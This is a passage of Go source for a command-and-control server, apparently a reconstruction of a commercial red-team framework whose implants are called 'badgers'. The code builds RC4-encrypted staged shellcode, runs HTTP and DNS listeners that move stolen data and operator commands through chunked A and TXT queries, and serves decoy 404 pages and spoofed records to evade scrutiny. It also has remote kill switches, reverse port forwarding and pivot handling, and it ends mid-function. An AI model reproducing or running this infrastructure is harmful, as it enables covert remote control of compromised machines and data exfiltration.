func br_fetch_payload_config(conn *websocket.Conn, msg map[string]interface{}) {
	kind, _ := msg["type"].(string)
	edit, _ := msg["edit"].(bool)
	list := []interface{}{}
	for name, p := range payloadConfigs {
		list = append(list, map[string]interface{}{"name": name, "profile": p})
	}
	_ = kind
	_ = list
	write_websocket(conn, map[string]interface{}{
		"access": true, "status": true, "task": 31, "edit": edit,
	})
}

// br_delete_payload_config removes a payload profile.
func br_delete_payload_config(conn *websocket.Conn, msg map[string]interface{}) {
	name, _ := msg["payload_config"].(string)
	stateMutex.Lock()
	delete(payloadConfigs, name)
	stateMutex.Unlock()
	write_websocket(conn, map[string]interface{}{
		"access": true, "status": true, "task": 32,
	})
}

// br_set_autoruns adds autorun commands executed for new badgers.
func br_set_autoruns(conn *websocket.Conn, msg map[string]interface{}) {
	resp := map[string]interface{}{"access": true, "status": false, "task": 33}
	for _, key := range []string{"autorun", "autorun-shared"} {
		if v, ok := msg[key]; ok {
			if s, ok := v.(string); ok {
				stateMutex.Lock()
				autoruns = append(autoruns, s)
				resp["status"] = true
				resp["autoruns"] = append([]interface{}{}, autoruns...)
				stateMutex.Unlock()
			}
		}
	}
	if v, ok := msg["autoruns"]; ok {
		added := interface2slice(v)
		stateMutex.Lock()
		autoruns = append(autoruns, added...)
		resp["status"] = true
		resp["autoruns"] = append([]interface{}{}, autoruns...)
		stateMutex.Unlock()
		go verbosity_logger(fmt.Sprintf("%d Autorun(s) added", len(added)))
	}
	write_websocket(conn, resp)
}

// br_fetch_autoruns returns the autorun list.
func br_fetch_autoruns(conn *websocket.Conn) {
	write_websocket(conn, map[string]interface{}{
		"access": true, "status": true, "task": 34, "autoruns": nilIfEmpty(autoruns),
	})
}

// br_delete_autoruns removes autoruns.
func br_delete_autoruns(conn *websocket.Conn, msg map[string]interface{}) {
	del := interface2slice(msg["autoruns"])
	stateMutex.Lock()
	kept := []interface{}{}
	for _, a := range autoruns {
		remove := false
		for _, d := range del {
			if jsonValue(a) == jsonValue(d) {
				remove = true
			}
		}
		if !remove {
			kept = append(kept, a)
		}
	}
	autoruns = kept
	stateMutex.Unlock()

	write_websocket(conn, map[string]interface{}{
		"access": true, "status": true, "task": 35,
	})
}

// br_set_stage attaches a stager profile to a listener.
func br_set_stage(conn *websocket.Conn, msg map[string]interface{}) {
	name, _ := msg["listener_name"].(string)
	profile, _ := msg["profile"].(string)
	remove, _ := msg["remove"].(bool)

	stateMutex.Lock()
	info := listeners[name]
	if info != nil {
		if remove {
			delete(payloadStages, name)
			delete(info, "stager")
		} else {
			count := int64(0)
			switch v := msg["stage_count"].(type) {
			case float64:
				count = int64(v)
			case int64:
				count = v
			}
			stager := map[string]interface{}{"profile": profile, "stage_count": count}
			info["stager"] = stager
			payloadStages[name] = stager
		}
	}
	stateMutex.Unlock()

	resp := map[string]interface{}{"access": true, "status": true, "task": 41}
	if _, ok := msg["listener_name"]; ok {
		resp["listener_name"] = name
	}
	write_websocket(conn, resp)
}

// br_get_stage builds and returns the staged badger for a listener.
func br_get_stage(conn *websocket.Conn, msg map[string]interface{}) {
	name, _ := msg["listener_name"].(string)
	build, _ := msg["build"].(bool)
	savePath, _ := msg["save_path"].(string)

	stateMutex.Lock()
	info := listeners[name]
	stage, hasStage := payloadStages[name]
	if info != nil {
		if st, ok := info["stager"].(map[string]interface{}); ok {
			stage = st
			hasStage = true
		} else if st, ok := info["stager"].(string); ok {
			stage = map[string]interface{}{"profile": st, "stage_count": int64(0)}
			hasStage = true
		}
	}
	stateMutex.Unlock()

	if info == nil {
		returnError(conn, 40, 404, "Listener not found")
		return
	}
	if info["type"] == "doh" {
		write_websocket(conn, map[string]interface{}{
			"access": true, "status": false, "task": 40,
			"error": "Dns Over Https does not support staging",
		})
		return
	}
	if !hasStage || !build {
		write_websocket(conn, map[string]interface{}{
			"access": true, "status": true, "task": 40,
			"profile": stage, "payload_config": payloadConfigs,
		})
		return
	}

	payload, err := br_stage_builder(info, stage)
	if err != nil {
		write_websocket(conn, map[string]interface{}{
			"access": true, "status": false, "task": 40, "error": err.Error(),
		})
		return
	}
	if savePath != "" {
		os.WriteFile(savePath, payload, 0644)
	}
	write_websocket(conn, map[string]interface{}{
		"access": true, "status": true, "task": 40,
		"stage": payload, "build": build, "save_path": savePath,
	})
}

// convert_shellcode renders a byte slice as a C array or as \xNN escapes.
func convert_shellcode(data []byte, mode int) string {
	var sb strings.Builder
	switch mode {
	case 1:
		// "0xNN, 0xNN, ..." with the trailing ", " stripped
		for _, b := range data {
			sb.WriteString(fmt.Sprintf("0x%02x, ", b))
		}
		s := sb.String()
		if len(s) >= 2 {
			s = s[:len(s)-2]
		}
		return s
	default:
		// default mode (0): "\xNN\xNN..."
		for _, b := range data {
			sb.WriteString(fmt.Sprintf("\\x%02x", b))
		}
		return sb.String()
	}
}

// buildStageShellcodeConfig mirrors the stage branch of the original
// shc_config_builder: payload_arg_builder on the named profile with format=3,
// followed by bytes_to_opcode64/86, staging-args packing and jump opcode.
func buildStageShellcodeConfig(profileName string, x86 bool) (string, error) {
	stateMutex.Lock()
	cfg0, ok := payloadConfigs[profileName]
	cfg := map[string]interface{}{}
	if ok {
		for k, v := range cfg0 {
			cfg[k] = v
		}
	}
	stateMutex.Unlock()
	if !ok {
		return "", fmt.Errorf("Invalid profile for generating staged payload")
	}
	arch := "x64"
	if x86 {
		arch = "x86"
	}
	cfg["arch"] = arch
	args := payload_arg_builder(nil, cfg)
	// The fixed 32-bit format record (payload_arg_builder with type=3) is
	// followed by the wrapper generated by bytes_to_opcode86/64.
	var wrapped string
	if x86 {
		wrapped = bytes_to_opcode86(args, 0, true)
	} else {
		wrapped = bytes_to_opcode64(args, 0, true)
	}
	return wrapped, nil
}

// buildStageZero implements the type2 staged response of the original HTTP
// handler: it validates the listener stager, builds the stage-core wrapper
// with shc_config_builder, RC4-encrypts it with the global badger key and
// decrements the stage counter.
func (h *c2_arghandler) buildStageZero(x86 bool) []byte {
	stateMutex.Lock()
	info := listeners[h.this_c2_id]
	if info == nil {
		stateMutex.Unlock()
		verbosity_logger(fmt.Sprintf("No stage configured for: %s", h.this_c2_id))
		return nil
	}
	stager, _ := info["stager"].(map[string]interface{})
	if stager == nil {
		stateMutex.Unlock()
		verbosity_logger(fmt.Sprintf("No stage configured for: %s", h.this_c2_id))
		return nil
	}
	count := numOf(stager["stage_count"])
	if count == 0 {
		delete(info, "stager")
		delete(payloadStages, h.this_c2_id)
		stateMutex.Unlock()
		verbosity_logger(fmt.Sprintf("Stage count is zero: %s", h.this_c2_id))
		return nil
	}
	profile, _ := stager["profile"].(string)
	stateMutex.Unlock()

	if profile == "" {
		return nil
	}
	args, err := buildStageShellcodeConfig(profile, x86)
	if err != nil {
		verbosity_logger("Error building stage")
		return nil
	}
	archStr := "x64"
	coreName := "stage_core_stealth_rtl"
	prefix := "\\x48\\x83\\xe4\\xf0"
	if x86 {
		archStr = "x86"
		coreName = "stage_core_rtl"
		prefix = "\\x83\\xe4\\xf8"
	}
	core := moduleBytesArch(coreName, archStr)
	stage := prefix + args + convert_shellcode(core, 0)
	stage = strings.ReplaceAll(stage, "\\x", "")
	raw, err := hex.DecodeString(stage)
	if err != nil {
		verbosity_logger("Error building stage")
		return nil
	}
	enc := rc4EncryptDllToBytes(globalBadgerKey, raw)
	out := []byte(base64.StdEncoding.EncodeToString(enc))

	stateMutex.Lock()
	if st, ok := listeners[h.this_c2_id]["stager"].(map[string]interface{}); ok {
		st["stage_count"] = numOf(st["stage_count"]) - 1
	}
	stateMutex.Unlock()
	verbosity_logger(fmt.Sprintf("Staged %s [%d bytes]", archStr, len(raw)))
	return out
}

// encodeResponse obfuscates an outgoing command for a badger.
func (h *c2_arghandler) encodeResponse(cmd []byte) []byte {
	enc := rc4EncryptDllToBytes(rc4KeyMaterial, cmd)
	return []byte(base64.StdEncoding.EncodeToString(enc))
}

// empty_response returns the configured filler body.
func (h *c2_arghandler) empty_response() string {
	return "<!DOCTYPE HTML><html><head><title>404 Not Found</title></head><body><h1>Not Found</h1></body></html>"
}

// deauth_badger_handler logs a badger request that failed User-Agent checks.
func deauth_badger_handler(w http.ResponseWriter, r *http.Request, msg string, writePage bool) {
	head := fmt.Sprintf("[t] %s\n[r] %s => %s %s\n[u] %s\n",
		time.Now().String(), r.RemoteAddr, r.Method, r.RequestURI, r.Header.Get("User-Agent"))
	activity := head + fmt.Sprintf("[!] %s\n", msg)

	var sb strings.Builder
	if msg != "" {
		sb.WriteString(msg)
		sb.WriteString("\n")
	} else {
		sb.WriteString("\n")
	}
	sb.WriteString(fmt.Sprintf("[+] Verb: %s\n", r.Method))
	sb.WriteString(fmt.Sprintf("[+] Remote Address: %s\n", r.RemoteAddr))
	sb.WriteString(fmt.Sprintf("[+] Request URI: %s\n", r.RequestURI))
	for k, vals := range r.Header {
		sb.WriteString(fmt.Sprintf("[+] %s: %s\n", k, vals))
	}
	sb.WriteString(fmt.Sprintf("[+] Time: %s\n", time.Now().String()))
	sb.WriteString(fmt.Sprintf("[+] Protocol: %s\n", r.Proto))
	if r.Method == "GET" {
		sb.WriteString(fmt.Sprintf("[+] Get Form: %s\n", r.URL.Query()))
	}
	sb.WriteString(strings.Repeat("-", 82) + ">\n")

	if writePage {
		stateMutex.Lock()
		page := rootPage
		stateMutex.Unlock()
		if _, err := w.Write([]byte(page)); err != nil {
			go verbosity_logger(fmt.Sprintf("Websocket error: %s", err.Error()))
		}
	}
	badger_logger("deauth", sb.String(), true)
	stateMutex.Lock()
	lastWebActivity = activity
	stateMutex.Unlock()
	go broadcast_handler(map[string]interface{}{
		"access": true,
		"status": true,
		"task":   39,
		"deauth": activity,
	})
}

// root_uri_handler is the fallback page handler: it records the request in the
// dashboard "web_activity" field and answers with the static 404 page.
func root_uri_handler(w http.ResponseWriter, r *http.Request) {
	head := fmt.Sprintf("[t] %s\n[r] %s => %s %s\n[u] %s\n",
		time.Now().String(), r.RemoteAddr, r.Method, r.RequestURI, r.Header.Get("User-Agent"))
	stateMutex.Lock()
	lastWebActivity = head
	stateMutex.Unlock()

	var sb strings.Builder
	sb.WriteString("\n")
	sb.WriteString(fmt.Sprintf("[+] Verb: %s\n", r.Method))
	sb.WriteString(fmt.Sprintf("[+] Remote Address: %s\n", r.RemoteAddr))
	sb.WriteString(fmt.Sprintf("[+] Request URI: %s\n", r.RequestURI))
	for k, vals := range r.Header {
		sb.WriteString(fmt.Sprintf("[+] %s: %s\n", k, vals))
	}
	sb.WriteString(fmt.Sprintf("[+] Time: %s\n", time.Now().String()))
	sb.WriteString(fmt.Sprintf("[+] Protocol: %s\n", r.Proto))
	if r.Method == "GET" {
		sb.WriteString(fmt.Sprintf("[+] Get Form: %s\n", r.URL.Query()))
	} else if r.Method == "POST" {
		if body, err := io.ReadAll(r.Body); err == nil {
			sb.WriteString(fmt.Sprintf("[+] Post Body:\n%s\n", body))
		}
	}
	sb.WriteString(strings.Repeat("-", 82) + ">\n")

	badger_logger("web", sb.String(), true)
	go broadcast_handler(map[string]interface{}{
		"access": true,
		"status": true,
		"task":   39,
		"web":    head,
	})

	// The fallback page is the configured root_page string, written verbatim
	// (no Content-Type is set when it is empty).
	stateMutex.Lock()
	page := rootPage
	stateMutex.Unlock()
	if _, err := w.Write([]byte(page)); err != nil {
		go verbosity_logger(fmt.Sprintf("Websocket error: %s", err.Error()))
	}
}

// ---------------------------------------------------------------------------
// DNS (DoH) listener
// ---------------------------------------------------------------------------

// The DNS transport uses two maps protected by stateMutex (main.qword_B59088
// and main.qword_B59090 in the original binary):
//
//	dnsARequests:  uid -> {"len": int64, "fragments": map[int]string,
//	                       "randnum": string}
//	dnsTXTRequests: uid -> {"fragments": map[int][]byte, "randnum": string}
//
// A-record queries upload the badger payload in chunks (one DNS label per
// chunk, <= 63 bytes); once every chunk is present the assembled body is
// processed by dns_payload_body_handler.  Any response is split into
// 254-byte chunks and stored in dnsTXTRequests, where the badger fetches it
// with TXT queries.

func dnsSplitQuery(qname, dnshost string) []string {
	parts := strings.Split(qname, dnshost)
	if len(parts) == 0 {
		return nil
	}
	trimmed := strings.TrimRight(parts[0], ".")
	if trimmed == "" {
		return nil
	}
	return strings.Split(trimmed, ".")
}

func dnsAppendA(reply *dns.Msg, qname, ip string) {
	reply.Answer = append(reply.Answer, &dns.A{
		Hdr: dns.RR_Header{Name: qname, Rrtype: dns.TypeA, Class: dns.ClassINET, Ttl: 60},
		A:   net.ParseIP(ip),
	})
}

func dnsAppendTXT(reply *dns.Msg, qname, txt string) {
	reply.Answer = append(reply.Answer, &dns.TXT{
		Hdr: dns.RR_Header{Name: qname, Rrtype: dns.TypeTXT, Class: dns.ClassINET, Ttl: 1},
		Txt: []string{txt},
	})
}

func dnsWriteMsg(w dns.ResponseWriter, reply *dns.Msg, errMsg string) {
	if err := w.WriteMsg(reply); err != nil && errMsg != "" {
		go verbosity_logger(errMsg)
	}
}

// handle_final_dnsA_requests assembles all fragments of an A-record upload,
// runs the payload body handler and stores the response (if any) for TXT
// retrieval.
func handle_final_dnsA_requests(w dns.ResponseWriter, reply *dns.Msg, h *c2_arghandler, qname, uid string, remainder int64, randnum string) {
	stateMutex.Lock()
	req := dnsARequests[uid]
	fragments, _ := req["fragments"].(map[int]string)
	if fragments == nil {
		fragments = map[int]string{}
	}
	keys := make([]int, 0, len(fragments))
	for k := range fragments {
		keys = append(keys, k)
	}
	sort.Ints(keys)
	var sb strings.Builder
	for _, k := range keys {
		sb.WriteString(fragments[k])
	}
	assembled := sb.String()
	delete(dnsARequests, uid)
	stateMutex.Unlock()

	if dnsDebug {
		go verbosity_logger(fmt.Sprintf("DNS-A: All chunks assembled. %d bytes received", len(assembled)))
	}

	remoteAddr := w.RemoteAddr().String()
	resp, ok := dns_payload_body_handler(h, uid, []byte(assembled), remoteAddr)
	if ok && resp != nil {
		chunks := map[int][]byte{}
		idx := 0
		rest := resp
		for len(rest) >= 254 {
			chunks[idx] = rest[:254]
			rest = rest[254:]
			idx++
		}
		chunks[idx] = rest

		stateMutex.Lock()
		dnsTXTRequests[uid] = map[string]interface{}{
			"fragments": chunks,
			"randnum":   randnum,
		}
		stateMutex.Unlock()

		dnsAppendA(reply, qname, h.checkinA)
		dnsWriteMsg(w, reply, "DNS-A: Error writing response")
		return
	}
	dnsAppendA(reply, qname, h.idleA)
	dnsWriteMsg(w, reply, "DNS-A: Error writing response")
}

// handle_existing_dnsA_requests appends the next chunk of an A-record upload.
func handle_existing_dnsA_requests(w dns.ResponseWriter, reply *dns.Msg, h *c2_arghandler, qname, uid string, idx int64, chunk string, randnum string, randnumNum int64) {
	stateMutex.Lock()
	req := dnsARequests[uid]
	total, _ := req["len"].(int64)
	fragments, _ := req["fragments"].(map[int]string)
	if fragments == nil {
		fragments = map[int]string{}
		req["fragments"] = fragments
	}
	chunkIndex := idx - randnumNum
	added := false
	var sum int
	if chunkIndex == int64(len(fragments))+1 {
		fragments[int(chunkIndex)] = chunk
		for _, v := range fragments {
			sum += len(v)
		}
		added = true
	}
	stateMutex.Unlock()

	if added {
		totalChunks := total / 63
		if total%63 > 0 {
			totalChunks++
		}
		if dnsDebug {
			go verbosity_logger(fmt.Sprintf("DNS-A: Received %d/%d chunk(s)", chunkIndex, totalChunks))
		}
		if int64(sum) == total {
			handle_final_dnsA_requests(w, reply, h, qname, uid, total%63, randnum)
			return
		}
	}
	dnsAppendA(reply, qname, h.idleA)
	dnsWriteMsg(w, reply, "DNS-A: Error writing response")
}

// handle_new_dnsA_requests starts a new chunked A-record upload.
func handle_new_dnsA_requests(w dns.ResponseWriter, reply *dns.Msg, h *c2_arghandler, qname, uid string, total int64, randnum string) {
	stateMutex.Lock()
	dnsARequests[uid] = map[string]interface{}{
		"len":       total,
		"fragments": map[int]string{},
		"randnum":   randnum,
	}
	stateMutex.Unlock()

	if dnsDebug {
		go verbosity_logger(fmt.Sprintf("DNS-A: New chunked request of %d bytes", total))
	}
	dnsAppendA(reply, qname, h.idleA)
	dnsWriteMsg(w, reply, "Error writing DNS response")
}

// handle_dnsA_requests handles a DNS A record query.
func handle_dnsA_requests(w dns.ResponseWriter, reply *dns.Msg, h *c2_arghandler, qname, dnshost string) {
	labels := dnsSplitQuery(qname, dnshost)
	if len(labels) == 3 {
		part0, part1, part2 := labels[0], labels[1], labels[2]
		stateMutex.Lock()
		_, exists := dnsARequests[part2]
		stateMutex.Unlock()

		if exists {
			stateMutex.Lock()
			randnum, _ := dnsARequests[part2]["randnum"].(string)
			stateMutex.Unlock()
			if len(part0) != len(randnum) || part0 != randnum {
				idx, err1 := strconv.ParseInt(part0, 16, 64)
				rn, err2 := strconv.ParseInt(randnum, 16, 64)
				if err1 == nil && err2 == nil {
					handle_existing_dnsA_requests(w, reply, h, qname, part2, idx, part1, randnum, rn)
					return
				}
			}
		} else {
			total, err := strconv.ParseInt(part1, 16, 64)
			if err == nil {
				handle_new_dnsA_requests(w, reply, h, qname, part2, total, part0)
				return
			}
		}
	}

	go verbosity_logger(fmt.Sprintf("DNS-A: Uncoupled query: %s", qname))
	dnsAppendA(reply, qname, "127.0.0.1")
	dnsWriteMsg(w, reply, "Error writing DNS response")
}

// handle_existing_dnsTXT_requests serves a chunk of a pending TXT response.
func handle_existing_dnsTXT_requests(w dns.ResponseWriter, reply *dns.Msg, h *c2_arghandler, qname, uid string, idx int64) {
	stateMutex.Lock()
	req := dnsTXTRequests[uid]
	fragments, _ := req["fragments"].(map[int][]byte)
	randnum, _ := req["randnum"].(string)
	stateMutex.Unlock()

	rn, err := strconv.ParseInt(randnum, 16, 64)
	if err != nil {
		go verbosity_logger(fmt.Sprintf("DNS-TXT: Uncoupled query: %s", qname))
		dnsAppendTXT(reply, qname, h.spoofTxt)
		dnsWriteMsg(w, reply, "Error writing DNS response")
		return
	}

	count := int64(len(fragments))
	if idx != count {
		chunkIdx := idx - rn
		if count > chunkIdx {
			chunk := fragments[int(chunkIdx)]
			dnsAppendTXT(reply, qname, string(chunk))
			dnsWriteMsg(w, reply, "Error writing DNS response")
			if dnsDebug {
				go verbosity_logger(fmt.Sprintf("DNS-TXT: Sent %d/%d chunk(s)", chunkIdx+1, count))
			}
			return
		}
		go verbosity_logger(fmt.Sprintf("DNS-TXT: Uncoupled query: %s", qname))
		dnsAppendTXT(reply, qname, h.spoofTxt)
		dnsWriteMsg(w, reply, "Error writing DNS response")
		return
	}

	// idx == len(fragments): the badger finished fetching all chunks.
	dnsAppendTXT(reply, qname, h.idleA)
	dnsWriteMsg(w, reply, "Error writing DNS response")
	stateMutex.Lock()
	delete(dnsTXTRequests, uid)
	stateMutex.Unlock()
	if dnsDebug {
		go verbosity_logger("DNS-TXT: All chunks sent")
	}
}

// handle_new_dnsTXT_requests reports the number of pending TXT chunks.
func handle_new_dnsTXT_requests(w dns.ResponseWriter, reply *dns.Msg, qname, uid string) {
	stateMutex.Lock()
	req := dnsTXTRequests[uid]
	fragments, _ := req["fragments"].(map[int][]byte)
	count := len(fragments)
	stateMutex.Unlock()

	dnsAppendTXT(reply, qname, strconv.FormatInt(int64(count), 10))
	dnsWriteMsg(w, reply, "Error writing DNS response")
	if dnsDebug {
		go verbosity_logger(fmt.Sprintf("DNS-TXT: Sending %d chunk(s)", count))
	}
}

// handle_dnsTXT_requests handles a DNS TXT record query.
func handle_dnsTXT_requests(w dns.ResponseWriter, reply *dns.Msg, h *c2_arghandler, qname, dnshost string) {
	labels := dnsSplitQuery(qname, dnshost)
	if len(labels) == 2 {
		part0, part1 := labels[0], labels[1]
		stateMutex.Lock()
		_, exists := dnsTXTRequests[part1]
		stateMutex.Unlock()
		if exists {
			if idx, err := strconv.ParseInt(part0, 16, 64); err == nil {
				handle_existing_dnsTXT_requests(w, reply, h, qname, part1, idx)
				return
			}
		}
	} else if len(labels) == 1 {
		part0 := labels[0]
		stateMutex.Lock()
		_, exists := dnsTXTRequests[part0]
		stateMutex.Unlock()
		if exists {
			handle_new_dnsTXT_requests(w, reply, qname, part0)
			return
		}
	}

	go verbosity_logger(fmt.Sprintf("DNS-TXT: Suspicious or cached query-0: %s", qname))
	dnsAppendTXT(reply, qname, h.spoofTxt)
	dnsWriteMsg(w, reply, "Error writing DNS response")
}

// dns_request_handler dispatches A/TXT queries.
func (h *c2_arghandler) dns_request_handler(w dns.ResponseWriter, m *dns.Msg) {
	reply := new(dns.Msg)
	reply.Id = m.Id
	reply.Response = true
	reply.Opcode = m.Opcode
	if m.Opcode == 0 {
		reply.RecursionDesired = m.RecursionDesired
		reply.CheckingDisabled = m.CheckingDisabled
	}
	reply.Rcode = 0
	if len(m.Question) > 0 {
		reply.Question = make([]dns.Question, 1)
		reply.Question[0] = m.Question[0]
	}
	reply.Compress = false

	dnshost := strings.ToLower(h.dnshost + ".")
	if m.Opcode == 0 {
		for _, q := range reply.Question {
			qname := strings.ToLower(q.Name)
			switch q.Qtype {
			case dns.TypeA:
				handle_dnsA_requests(w, reply, h, qname, dnshost)
			case dns.TypeTXT:
				handle_dnsTXT_requests(w, reply, h, qname, dnshost)
			}
		}
	}
}

// run_dns_listener starts the DoH (UDP DNS) listener.
func run_dns_listener(name string, info map[string]interface{}) {
	cancelCh := make(chan struct{})
	stateMutex.Lock()
	listenerCancels[name] = cancelCh
	stateMutex.Unlock()

	host := fmt.Sprint(info["host"])
	hosts := strings.Split(fmt.Sprint(info["dnshost"]), ",")
	checkinA := fmt.Sprint(info["checkinA"])
	idleA := fmt.Sprint(info["idleA"])
	port := fmt.Sprint(info["port"])
	spoofTxt := fmt.Sprint(info["spoofTxt"])
	addr := host + ":" + port

	ctx, cancel := context.WithCancel(context.Background())
	mux := dns.NewServeMux()

	// Remote kill switch: a query for this crafted name returns idleA and
	// shuts the listener down.
	killName := "c0d817e3675adf34f1839e58e46ecb63." + hosts[0]
	mux.HandleFunc(killName, func(w dns.ResponseWriter, r *dns.Msg) {
		reply := new(dns.Msg)
		reply.SetReply(r)
		if len(r.Question) > 0 {
			reply.Answer = append(reply.Answer, &dns.A{
				Hdr: dns.RR_Header{Name: r.Question[0].Name, Rrtype: dns.TypeA, Class: dns.ClassINET, Ttl: 60},
				A:   net.ParseIP(idleA),
			})
		}
		w.WriteMsg(reply)
		go verbosity_logger("DNS listener shutdown initiated remotely")
		cancel()
	})

	for _, h := range hosts {
		handler := &c2_arghandler{
			this_c2:    "doh://" + addr,
			this_c2_id: name,
			dnshost:    h,
			checkinA:   checkinA,
			idleA:      idleA,
			spoofTxt:   spoofTxt,
		}
		mux.Handle(h, dns.HandlerFunc(handler.dns_request_handler))
	}

	srv := &dns.Server{Addr: addr, Net: "udp", Handler: mux}
	go verbosity_logger("Starting listener doh://" + fmt.Sprint(info["dnshost"]))
	go func() {
		if err := srv.ListenAndServe(); err != nil {
			go verbosity_logger("Error starting DNS listener: " + err.Error())
		}
	}()

	select {
	case <-cancelCh:
		cancel()
	case <-ctx.Done():
	}
	srv.ShutdownContext(ctx)
	stateMutex.Lock()
	delete(listenerCancels, name)
	stateMutex.Unlock()
	go verbosity_logger("DNS listener killed")
}

// run_http_listener registers the mux and starts the HTTP(S) server.
func run_http_listener(name string, info map[string]interface{}) {
	cancel := make(chan struct{})
	stateMutex.Lock()
	listenerCancels[name] = cancel
	stateMutex.Unlock()

	port := numOf(info["port"])
	if port == 0 {
		port = 443
	}
	host := fmt.Sprint(info["host"])
	secure, _ := info["ssl"].(bool)
	scheme := "http://"
	if secure {
		scheme = "https://"
	}
	handler := &c2_arghandler{
		this_c2:    scheme + host + ":" + fmt.Sprint(port),
		this_c2_id: name,
		useragent:  fmt.Sprint(info["useragent"]),
	}

	mux := http.NewServeMux()
	// Remote kill switch: POST /c0d817... with a valid operator user/token
	// acknowledges with {"access":true,"status":true} and shuts the listener
	// down.  Invalid requests fall through to the configured root page.
	mux.HandleFunc("/"+ratelPath, func(w http.ResponseWriter, r *http.Request) {
		if r.Method != http.MethodPost {
			root_uri_handler(w, r)
			return
		}
		body, err := io.ReadAll(r.Body)
		if err != nil {
			root_uri_handler(w, r)
			return
		}
		var m map[string]interface{}
		if err := json.Unmarshal(body, &m); err != nil {
			root_uri_handler(w, r)
			return
		}
		u, okU := m["user"].(string)
		tk, okT := m["token"].(string)
		if !okU || !okT || tk == "inactive" {
			root_uri_handler(w, r)
			return
		}
		stateMutex.Lock()
		creds, ok := users[u]
		if !ok || len(creds) < 1 {
			stateMutex.Unlock()
			root_uri_handler(w, r)
			return
		}
		if creds[0] != tk {
			stateMutex.Unlock()
			root_uri_handler(w, r)
			return
		}
		if len(creds) > 1 {
			creds[1] = time.Now().Format(layoutDateTime)
		}
		stateMutex.Unlock()

		out, _ := json.Marshal(map[string]interface{}{"access": true, "status": true})
		w.Header().Set("Content-Type", "application/json")
		if _, err := w.Write(out); err != nil {
			go verbosity_logger(fmt.Sprintf("Websocket error: %s", err.Error()))
		}
		stateMutex.Lock()
		if c := listenerCancels[name]; c != nil {
			closed := false
			select {
			case <-c:
				closed = true
			default:
			}
			if !closed {
				close(c)
			}
		}
		stateMutex.Unlock()
	})
	mux.HandleFunc("/"+ratelPath+"/", handler.http_request_handler)
	mux.HandleFunc("/", handler.http_request_handler)

	stateMutex.Lock()
	listenerMux[name] = mux
	stateMutex.Unlock()

	server := &http.Server{
		Addr:    fmt.Sprintf("%s:%d", host, port),
		Handler: mux,
	}

	verbosity_logger(fmt.Sprintf("Starting listener %s%s:%d", scheme, host, port))

	go func() {
		var err error
		if secure {
			err = server.ListenAndServeTLS(sslCertFile, sslKeyFile)
		} else {
			err = server.ListenAndServe()
		}
		if err != nil && err != http.ErrServerClosed {
			verbosity_logger("Error creating listener: " + err.Error())
		}
		verbosity_logger("Listener killed")
	}()

	go func() {
		<-cancel
		server.Close()
	}()
}

// rportfwd_recv handles the reverse port forward channel data.
func rportfwd_recv(uid string, text string) {
	if strings.Contains(text, "[-] Server sent 0 bytes. Closing connection (rportfwd)") {
		badger_logger(uid, "[-] Server sent 0 bytes. Closing connection (rportfwd) [", false)
	}
	badger_logger(uid, text, false)
	if strings.Contains(text, "sockettcp_send") {
		// forward to the badger command queue
		stateMutex.Lock()
		badgerCmdQ[uid] = append(badgerCmdQ[uid], text)
		stateMutex.Unlock()
	}
}

// parsePivotLoop unwraps a badger post map nested under a known badger uid
// (main.parsePivotLoop).  The original checks every known badger key in the
// map and recurses into the first nested map, building a "-<>-" uid chain.
func parsePivotLoop(post map[string]interface{}, prefix string) map[string]interface{} {
	stateMutex.Lock()
	keys := make([]string, 0, len(badgers))
	for k := range badgers {
		keys = append(keys, k)
	}
	stateMutex.Unlock()
	for _, k := range keys {
		if v, ok := post[k]; ok {
			if inner, ok := v.(map[string]interface{}); ok {
				return parsePivotLoop(inner, prefix+k+"-<>-")
			}
		}
	}
	return post
}

// parsePivotGraph builds the pivot tree from a list of badger uids.
func parsePivotGraph(uids []string) []interface{} {
	children := []interface{}{}
	for _, u := range uids {
		children = append(children, map[string]interface{}{"name": u, "children": []interface{}{}})
	}
	return children
}

// regexp helpers used by the payload generator.
var (
	reTempFile = regexp.MustCompile(`/tmp/-Wall[A-Za-z0-9]+`)
)

var _ = tls.VersionTLS12
var _ sync.Mutex
var _ = mime.TypeByExtension

// ---------------------------------------------------------------------------
// Badger protocol (reconstructed core; original process_badger_* family)
// ---------------------------------------------------------------------------

type parsedBadgerEntry struct {
	Entry           string
	Type            int
	Init            BadgerInitAuthStruct
	Staged          BadgerStagedAuthStruct
	CheckinData     BadgerCheckinDataAuthStruct
	CheckinDownload BadgerCheckinDownloadAuthStruct
}

func (p parsedBadgerEntry) stagedArch() bool { return p.Staged.Field1 == 0 }

func extract_badger_post_data(data []byte, encoding string) (map[string]interface{}, bool) {
	var decoded []byte
	var err error
	switch encoding {
	case "Base64":
		decoded, err = base64.StdEncoding.DecodeString(string(data))
	case "Base32":
		var r io.Reader = base32.NewDecoder(base32.StdEncoding, strings.NewReader(string(data)))
		decoded, err = io.ReadAll(r)
	case "Hex":
		decoded, err = hex.DecodeString(string(data))
	default:
		return nil, false
	}
	if err != nil {
		return nil, false
	}
	keys := [][]byte{[]byte(commEncKey), globalBadgerKey}
	for _, key := range keys {
		if len(key) == 0 {
			continue
		}
		plain := rc4EncryptDllToBytes(key, decoded)
		plain = bytes.Trim(plain, "\x00")
		var m map[string]interface{}
		if json.Unmarshal(plain, &m) == nil {
			return m, true
		}
	}
	return nil, false
}

func parse_badger_entry(m map[string]interface{}) (parsedBadgerEntry, error) {
	var out parsedBadgerEntry
	if m == nil {
		return out, fmt.Errorf("invalid badger entry")
	}
	if _, ok := m["0"]; !ok {
		return out, fmt.Errorf("missing badger entry")
	}
	raw, err := json.Marshal(m)
	if err != nil {
		return out, err
	}
	if _, ok := m["1"]; ok {
		if err := json.Unmarshal(raw, &out.Init); err != nil {
			return out, err
		}
		out.Type = 1
		out.Entry = out.Init.Field0
		return out, nil
	}
	if _, ok := m["3"]; ok {
		if err := json.Unmarshal(raw, &out.Staged); err != nil {
			return out, err
		}
		out.Type = 2
		out.Entry = out.Staged.Field0
		return out, nil
	}
	if v, ok := m["2"]; ok {
		gen, ok := v.(map[string]interface{})
		if !ok {
			return out, fmt.Errorf("invalid badger checkin")
		}
		if _, ok := gen["1"]; ok {
			if err := json.Unmarshal(raw, &out.CheckinDownload); err != nil {
				return out, err
			}
			out.Type = 4
			out.Entry = out.CheckinDownload.Field0
			return out, nil
		}
		if err := json.Unmarshal(raw, &out.CheckinData); err != nil {
			return out, err
		}
		out.Type = 3
		out.Entry = out.CheckinData.Field0
		return out, nil
	}
	return out, fmt.Errorf("unknown badger entry type")
}

func verifyBadgerEntryAuth(h *c2_arghandler, entry string) bool {
	stateMutex.Lock()
	defer stateMutex.Unlock()
	info, ok := listeners[h.this_c2_id]
	if !ok || info == nil {
